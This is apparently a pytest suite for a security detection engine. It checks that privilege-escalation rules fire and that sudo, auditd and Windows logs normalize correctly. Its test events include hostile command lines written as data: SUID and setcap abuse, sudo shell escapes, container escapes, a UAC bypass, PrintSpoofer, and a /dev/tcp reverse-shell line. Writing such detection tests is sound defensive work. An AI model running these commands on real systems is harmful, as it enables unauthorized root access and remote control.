from __future__ import annotations

import asyncio
import os
import shutil
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

import pytest
import pytest_asyncio
import redis.asyncio as redis

from app.engine.correlator import Correlator
from app.engine.registry import RuleRegistry
from app.normalizer.decoders import decode_event

RULES_DIR = Path("/app/rules") if Path("/app/rules").is_dir() else Path(__file__).resolve().parents[2] / "rules"
PRIVILEGE_RULES = RULES_DIR / "privilege_escalation.yml"


@pytest_asyncio.fixture
async def redis_store():
    configured = os.getenv("TEST_REDIS_URL", os.getenv("REDIS_URL", "redis://localhost:6379/0"))
    parts = urlsplit(configured)
    client = redis.from_url(urlunsplit((parts.scheme, parts.netloc, "/14", parts.query, parts.fragment)), decode_responses=True)
    await client.flushdb()
    yield client
    await client.flushdb()
    await client.aclose()


def event(category: str = "process", **fields):
    fields["event.category"] = category
    fields.setdefault("host.name", "priv-escalation-host")
    return decode_event(fields)


def test_privilege_escalation_rules_validate_and_hot_reload(tmp_path):
    shutil.copyfile(PRIVILEGE_RULES, tmp_path / PRIVILEGE_RULES.name)
    registry = RuleRegistry(tmp_path)
    initial = registry._read_files()
    by_id = {rule.rule_id: rule for rule in initial}
    assert set(by_id) == {str(number) for number in range(8001, 8007)}
    for rule in initial:
        assert rule.rule_number == int(rule.rule_id)
        assert rule.status == "stable" and rule.mitre_tactic_id == "TA0004"
        assert rule.level and rule.references and rule.detection and rule.falsepositives
        assert rule.threshold == 1

    asyncio.run(registry.load_initial())
    rule_path = tmp_path / PRIVILEGE_RULES.name
    rule_path.write_text(rule_path.read_text().replace("  cooldown: 60", "  cooldown: 61", 1))
    result = asyncio.run(registry.reload())
    assert result["updated"] == ["8001"] and result["rejected"] == []
    assert next(rule for rule in registry.snapshot if rule.rule_id == "8001").cooldown == 61


def test_sudo_auditd_and_windows_4672_normalization():
    sudo_command = decode_event("Jul 10 host sudo: alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash")
    assert sudo_command.event_category == "process"
    assert sudo_command.user.name == "alice"
    assert sudo_command.process.name == "sudo" and sudo_command.process.command_line == "sudo /bin/bash"

    sudo_denied = decode_event("Jul 10 host sudo: alice : user NOT in sudoers ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash")
    assert sudo_denied.event_category == "process" and sudo_denied.user.name == "alice"
    sudo_auth_failure = decode_event("sudo: pam_unix(sudo:auth): authentication failure; logname=alice uid=1000 euid=0 tty=/dev/pts/0 user=alice")
    assert sudo_auth_failure.event_category == "authentication" and sudo_auth_failure.event_outcome == "failure"
    assert sudo_auth_failure.user.name == "alice"

    audit = decode_event('type=SYSCALL msg=audit(1.0:2): arch=c000003e syscall=59 success=yes comm="sudo" exe="/usr/bin/sudo" a0="sudo" a1="-i" auid=1000')
    assert audit.event_category == "process" and audit.process.name == "sudo"
    assert "sudo -i" in audit.process.command_line

    special = decode_event({"EventID": "4672", "SubjectUserName": "admin", "PrivilegeList": "SeDebugPrivilege SeImpersonatePrivilege SeTakeOwnershipPrivilege", "Computer": "win01"})
    assert special.event_code == "4672" and special.event_category == "authentication"
    assert special.user.name == "admin"
    assert special.winlog.privileges == ["SeDebugPrivilege", "SeImpersonatePrivilege", "SeTakeOwnershipPrivilege"]


@pytest.mark.asyncio
async def test_privilege_escalation_rules_fire(redis_store):
    rules = [rule.model_dump() for rule in RuleRegistry(RULES_DIR)._read_files()]
    engine = Correlator(redis_store, rules)
    cases = [
        ("8001", event("file", **{"file.path": "/etc/sudoers.d/backdoor"}), 11),
        ("8001", event(**{"process.name": "sudo", "process.command_line": "sudo /bin/bash"}), 11),
        ("8002", event(**{"process.name": "chmod", "process.command_line": "chmod u+s /tmp/rootbash"}), 11),
        ("8002", event(**{"process.name": "find", "process.command_line": "find / -perm -4000 2>/dev/null"}), 11),
        ("8003", event(**{"process.command_line": r"sudo find . -exec /bin/sh \; -quit"}), 11),
        ("8003", event(**{"process.command_line": "sudo vim -c ':!/bin/bash'"}), 11),
        ("8004", event(**{"process.name": "setcap", "process.command_line": "setcap cap_setuid+ep /usr/bin/python3.11"}), 11),
        ("8005", event(**{"process.command_line": "nsenter --target 1 --mount --uts --ipc --net --pid -- bash"}), 15),
        ("8005", event(**{"process.command_line": "docker run -v /var/run/docker.sock:/var/run/docker.sock image"}), 15),
        ("8006", event(**{"process.parent_name": r"C:\\Windows\\System32\\fodhelper.exe", "process.name": "powershell.exe", "process.command_line": "powershell.exe"}), 15),
        ("8006", event(**{"process.command_line": "PrintSpoofer.exe -i -c cmd"}), 15),
    ]
    for rule_id, observed, severity in cases:
        alerts = await engine.evaluate(observed)
        alert = next((item for item in alerts if item.rule_id == rule_id), None)
        assert alert is not None, f"expected {rule_id}: {observed.model_dump()}"
        assert alert.severity == severity


@pytest.mark.asyncio
async def test_execution_plus_privilege_escalation_emits_rule_9001(redis_store):
    rules = [rule.model_dump() for rule in RuleRegistry(RULES_DIR)._read_files()]
    engine = Correlator(redis_store, rules)
    execution = event(**{
        "process.name": "bash",
        "process.command_line": "bash -i /dev/tcp/198.51.100.40/4444",
        "host.name": "chain-host",
        "source.ip": "198.51.100.40",
    })
    privilege_escalation = event(**{
        "process.name": "chmod",
        "process.command_line": "chmod u+s /tmp/rootbash",
        "host.name": "chain-host",
        "source.ip": "198.51.100.40",
    })
    assert any(alert.rule_id == "6001" for alert in await engine.evaluate(execution))
    alerts = await engine.evaluate(privilege_escalation)
    assert any(alert.rule_id == "8002" for alert in alerts)
    chain = next(alert for alert in alerts if alert.rule_id == "9001")
    assert chain.severity == 15
    assert {"6001", "8002"} <= set(chain.correlated_rule_ids)
